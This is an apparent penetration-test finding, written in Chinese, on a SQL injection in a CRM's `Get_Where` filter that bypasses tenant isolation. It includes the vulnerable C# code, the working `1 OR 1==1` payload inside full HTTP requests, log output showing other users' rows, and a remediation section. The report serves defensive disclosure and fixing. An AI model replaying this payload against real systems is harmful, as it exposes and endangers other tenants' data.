# H-2 `Search.Share` 注入导致跨租户数据读取

| 项 | 值 |
|---|---|
| **严重性** | High (CVSS 3.1 估算 6.5 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`) |
| **漏洞类型** | CWE-89 SQL 注入（布尔） / CWE-639 越权访问 |
| **前置条件** | 持有**任意**已登录账号会话 |
| **影响** | 绕过行级租户过滤，读取全部其他用户的客户数据 |
| **位置** | `src_HRTL_Client/HRTL_Client/Client.cs:1055-1066`（以及 11 个模块的同类 `Get_Where`） |
| **PCAP** | `pcap/H2-tenant-bypass.pcapng`（15.1 KB） |
| **执行日志** | `pcap/H2-tenant-bypass.log` |
| **重放脚本** | `probe_H2.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 漏洞代码

系统唯一的行级隔离手段（`Client.cs:1055-1066`）：

```csharp
private async Task<string> Get_Where(Input hr)
{
    string where = "[Del]=0";
    string text = await sc.Get_UserName();

    if (text != "admin")
    {
        // 租户隔离：只能看自己的，或被共享的
        where = where + " AND ([UserName]='" + sc.DBstr(text) + "' COLLATE NOCASE OR [Share]=1)";
    }

    if (hr.Search != null)
    {
        Search search = hr.Search;
        string share = (!string.IsNullOrWhiteSpace(hr.Search.Share))
                       ? hr.Search.Share
                       : (await h_Form.Get_Value("Other", "ClientShare", "Content"));
        search.Share = share;

        if (hr.Search.Share != "")
        {
            // ← 未加引号，且完全来自请求体
            where = where + " AND [Share]=" + sc.DBstr(hr.Search.Share);
        }
        ...
```

关键：`[Share]=` 后面**没有引号**，`DBstr` 只替换 `'` `(` `)` `\`，对 `OR`、`=`、数字完全无感。

最终拼出的 WHERE：

```sql
WHERE [Del]=0
  AND ([UserName]='h2low' COLLATE NOCASE OR [Share]=1)     -- 租户隔离
  AND [Share]=<攻击者控制的原始字符串>                        -- ← 注入点
```

传入 `1 OR 1==1` 后：

```sql
WHERE [Del]=0
  AND ([UserName]='h2low' COLLATE NOCASE OR [Share]=1)
  AND [Share]=1 OR 1==1
```

SQL 中 `AND` 优先级高于 `OR`，因此整段化简为 `(... AND [Share]=1) OR (1==1)` —— **恒真，租户条件被整体短路**。

## 2. 利用与证据

**PCAP 中两个 POST，同一个低权限 Cookie `h2tok`（账号 `h2low`，名下没有任何客户）：**

```http
# ① 基线：正常查询
POST /AJAX/Data.ashx
Cookie: userToken=h2tok
FormName=Client&Command=Get_List
Data={"PageIndex":1,"PageSize":50}
→ 返回行数: 0
```

```http
# ② 注入：Search.Share = "1 OR 1==1"
POST /AJAX/Data.ashx
Cookie: userToken=h2tok
FormName=Client&Command=Get_List
Data={"PageIndex":1,"PageSize":50,"Search":{"Share":"1 OR 1==1"}}
→ 返回行数: 2
```

**执行日志：**

```
[setup] h2low 无自有客户; 库里有 h2victim/admin 两位的客户
-- 基线: h2low 正常查 (应为空) --
返回行数: 0
-- 注入: Search.Share = "1 OR 1==1" --
返回行数: 2
   管理员独有客户
   受害者机密客户
```

**PCAP 中两次请求体的对比：**

```
Client,Get_List,{"PageIndex":1,"PageSize":50}
Client,Get_List,{"PageIndex":1,"PageSize":50,"Search":{"Share":"1 OR 1==1"}}
```

两次仅差一个 `Search.Share`，返回从 0 行变成他人名下 2 行 —— 归因清晰。

## 3. 影响面

同类 `AND [xxx]=` + `DBstr(...)` 未加引号的写法存在于 **11 个业务模块**的 `Get_Where`：

```
Client, Client_Contact, Client_Remind, Client_Discuss, Client_Intention,
Client_Aftermarket_Order, Client_SendProduct_Order, Client_Sale,
Client_File, Money, Note
```

这些模块覆盖客户、联系人、跟进记录、意向、售后单、发货单、销售、文档、回款、备忘 —— 即**几乎全部业务数据**。每个模块的 `Get_List` / `Get_Statistics` / 批量更新 / 删除都基于同一个可被短路的 `Get_Where`，因此影响不止"读"：

- `Client.cs:554` 批量改 `Flag`；
- `Client.cs:581` 批量软删除；
- `Client_File.cs:432` 批量删除文档；
- `Client.cs:603` 批量转移客户归属。

**即：低权限用户可读取并可批量篡改/删除其他租户的数据。**

## 4. 危害

- 跨租户读取全部客户资料（姓名、联系方式、跟进记录、成交金额等）；
- 可进一步用同一手法做批量更新/删除（数据完整性风险）；
- 与 **C-1**（直接下载整库）互为补充：C-1 未授权但暴露面大、易被发现；H-2 需要账号但可伪装成正常业务请求，隐蔽性更强。

## 5. 修复

```csharp
// 数值字段必须强类型解析，失败即拒绝
if (!int.TryParse(hr.Search.Share, out int share))
{
    // 不合法输入：忽略该条件或返回错误，绝不拼进 SQL
}
else
{
    where += " AND [Share]=" + share;    // int 拼接是安全的
}
```

通用要求：

1. **所有"数值上下文"字段一律 `TryParse` 强类型化**（`Share`、`ID`、`Group`、`Activation`、`ClientID` 的 `IN()` 列表成员等）；
2. 优先全站参数化（见 C-5），把 `DBstr` 从安全职责中彻底移除；
3. **租户隔离不能靠 WHERE 拼接**：应在数据访问层强制注入，且用括号完整包裹每个条件，避免优先级被 `OR` 短路；
4. 增加回归测试：对每个模块的 `Get_Where` 传入 `1 OR 1==1` 断言结果集为空。
